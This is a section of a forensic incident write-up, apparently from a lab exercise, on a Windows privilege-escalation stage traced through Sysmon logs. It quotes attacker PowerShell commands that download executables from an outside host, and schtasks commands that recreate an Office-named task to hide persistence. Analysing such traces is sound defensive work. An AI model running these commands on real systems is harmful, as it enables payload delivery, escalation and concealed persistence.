# Stage 5 - Privilege escalation

The operator did not need a second vulnerability to move from `benimaru` to `SYSTEM`. Two downloads and one execution did it.

## Two more fetches, both by PowerShell

Sysmon Event ID 1 records both downloads, each as `PowerShell.EXE` with `iwr` and `-outfile`, running as `TEMPEST\benimaru` from `C:\Users\benimaru\Downloads\`:

```
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" iwr http://phishteam.xyz/02dcf07/spf.exe -outfile spf.exe
"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" iwr http://phishteam.xyz/02dcf07/final.exe -outfile C:\ProgramData\final.exe
```

The second one is the interesting choice. `spf.exe` is dropped next to the other downloads, but `final.exe` is written to `C:\ProgramData`, a directory every local user can write to and every account can execute from. A payload placed there is available to a process running as any user, which is what a local escalation needs.

Evidence: [malicious.spf.exe.1.png](../../Evidence/06-Privilege-Escalation/malicious.spf.exe.1.png), [malicious.final.exe.2.png](../../Evidence/06-Privilege-Escalation/malicious.final.exe.2.png)

## How the escalation ran

The process record for `final.exe` names its parent:

- ParentImage: `C:\Users\benimaru\Downloads\spf.exe`
- ParentCommandLine: `"C:\Users\benimaru\Downloads\spf.exe" -c C:\ProgramData\final.exe`
- ParentUser: `TEMPEST\benimaru`
- ParentProcessId: 6828

So a binary running as the compromised user was handed the path of the payload in `ProgramData` and started it. The child process then reports:

- CommandLine: `"C:\ProgramData\final.exe"`
- User: `NT AUTHORITY\SYSTEM`
- CurrentDirectory: `C:\Windows\system32`

That is the escalation: the same executable, launched by `spf.exe`, runs as `SYSTEM` rather than as `benimaru`. The repository holds no hash, signature or version for `spf.exe`, so which escalation technique it uses is not recorded here. What is recorded is the shape of the result, a user-level process spawning a `SYSTEM` process.

Evidence: [spf.exe.execution.4.png](../../Evidence/06-Privilege-Escalation/spf.exe.execution.4.png), [malicious.final.exe.3.png](../../Evidence/06-Privilege-Escalation/malicious.final.exe.3.png)

## Hiding the foothold among Office tasks

The process list captured alongside these events shows the operator scheduling work with names that belong to Microsoft Office:

```
schtasks.exe /Delete /F /tn "Microsoft\Office\Office Feature Updates"
schtasks.exe /Delete /F /tn "Microsoft\Office\Office Feature Updates Logon"
schtasks.exe /Create /tn "Microsoft\Office\Office Feature Updates" /XML "C:\Program...
```

Deleting the genuine tasks and then recreating a task under the same name is masquerading. An analyst skimming a task list sees an Office maintenance job; the definition behind that name is supplied by the operator's XML file. The same column shows the account enumeration from the previous stage (`net.exe user`, `net1 localgroup`, `whoami /priv`) and `wsmprovhost.exe`, the host process for WinRM sessions.

Evidence: [malicious.final.exe.2.png](../../Evidence/06-Privilege-Escalation/malicious.final.exe.2.png)

## What this does not show

- Which vulnerability or technique `spf.exe` uses. No sample, hash or vendor advisory is held in this repository.
- The exact time `final.exe` started as `SYSTEM`; that field was not captured in the cell shown.
- The content of the scheduled task's XML definition, which is truncated in the screenshot.
